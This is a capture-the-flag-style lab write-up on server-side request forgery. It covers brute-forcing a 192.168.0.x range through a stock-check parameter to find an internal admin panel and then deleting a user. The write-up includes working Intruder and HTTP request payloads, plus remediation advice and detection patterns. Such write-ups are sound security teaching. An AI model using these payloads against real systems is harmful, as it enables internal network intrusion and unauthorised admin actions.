# Title: Basic SSRF Against Another Back-end System

# **Description**

The application's stock-check feature passes a client-controlled `stockApi` URL to an outbound HTTP request. In this variant, the target is not the local server but a separate internal back-end host on the `192.168.0.0/24` network. This internal host is not reachable from the public internet — only the application server can communicate with it.

Because the application makes no network restrictions on the `stockApi` parameter, it can be redirected to probe any IP address on the internal network. The last octet of the target IP is unknown, requiring a brute-force scan across the `/24` range (1–255) to identify which host is running the internal admin service on port 8080.

Burp Intruder automates this scan: one request per IP, identify the single host that returns `HTTP 200` with admin content, then send the targeted SSRF delete request to that host.

# **Steps to Exploit**

1. Intercept the **Check stock** POST request and send it to Burp **Intruder**.
2. In the `stockApi` parameter, replace the URL with `http://192.168.0.§1§:8080/admin`, setting the payload position on the final octet.
3. Configure the payload as a **Number** list from `1` to `255`.
4. Start the attack. Monitor the **Status** column — all responses will be `500` or `200` (no content) except one, which returns `HTTP 200` with admin panel HTML.
5. Note the live IP (e.g., `192.168.0.56`). Send a final targeted SSRF request:
   `stockApi=http://192.168.0.56:8080/admin/delete?username=carlos`
6. The server routes the request to the internal host which processes the deletion and returns `302 Found`.

# **Proof of Concept**

**Intruder payload (scanning the /24 range):**

```
stockApi=http%3A%2F%2F192.168.0.§1§%3A8080%2Fadmin
```

**Payload list:** Numbers 1–255 (integer sequence).

**Identifying the live host:** Single entry in Intruder results with `HTTP 200` and a non-trivial response length containing admin panel markup.

**Final SSRF exploitation request (example — IP will vary per lab instance):**

```
POST /product/stock HTTP/2
Host: YOUR-LAB-ID.web-security-academy.net
Cookie: session=YOUR_SESSION
Content-Type: application/x-www-form-urlencoded

stockApi=http%3A%2F%2F192.168.0.56%3A8080%2Fadmin%2Fdelete%3Fusername%3Dcarlos&productId=1&storeId=1
```

**Server response:**

```
HTTP/2 302 Found
Location: /admin
```

**Screenshot 1 – Burp Intruder results showing the single `HTTP 200` response identifying the live internal IP:**

![Intruder scan results with live IP](<images/Basic SSRF against another back-end system.png>)

**Screenshot 2 – Final SSRF POST request targeting the discovered IP to delete Carlos:**

![Final SSRF delete request](<images/Basic SSRF against another back-end system-1.png>)

**Screenshot 3 – Confirmation response after deletion:**

![Deletion confirmation](<images/Basic SSRF against another back-end system-2.png>)

# **Impact**

- Internal network hosts that are completely unreachable from the public internet can be accessed and controlled via SSRF.
- Administrative interfaces running on internal IPs with no authentication (relying on network isolation alone) are fully compromised.
- The `192.168.0.0/24` scan establishes a foothold for mapping the entire internal network topology.
- Any service on the internal network — databases, CI systems, monitoring tools, secrets vaults — is reachable through the same SSRF channel.
- Cloud environments are particularly at risk: SSRF can reach provider metadata APIs, internal load balancers, and inter-service APIs.

# **Mitigation / Remediation**

1. **Never expose a user-controlled URL as the target for server-side HTTP requests.** The stock API URL must be hardcoded on the server, not supplied by the client.
2. Implement egress filtering at the OS/network layer: the web server process must not be permitted to initiate connections to `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, or any other RFC 1918 address range.
3. Resolve the `stockApi` URL to an IP address before making the request, and block the request if the resolved IP falls in a disallowed range (DNS rebinding protection).
4. Apply authentication and authorization to all internal admin services — do not rely solely on network isolation as the access control mechanism.
5. Log and alert on all SSRF-indicative patterns: requests containing `192.168`, `10.`, `172.16`, `localhost`, or `169.254` in the `stockApi` parameter.

# **CVSS Score**

CVSS v3.1 Score: **9.1 (Critical)**
Vector: `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:N`

# **CVSS Justification**

| Metric | Value | Reasoning |
|---|---|---|
| Attack Vector | Network | Exploitable remotely via the stock check POST endpoint |
| Attack Complexity | Low | IP brute-force is automated and deterministic across a /24 range |
| Privileges Required | None | Stock check is accessible to unauthenticated users |
| User Interaction | None | Entirely attacker-driven |
| Scope | Changed | SSRF pivots from the public application into an isolated internal back-end network |
| Confidentiality | High | Internal admin panel and network services fully exposed |
| Integrity | High | Admin-level user deletion executed without credentials |
| Availability | None | No denial-of-service observed |
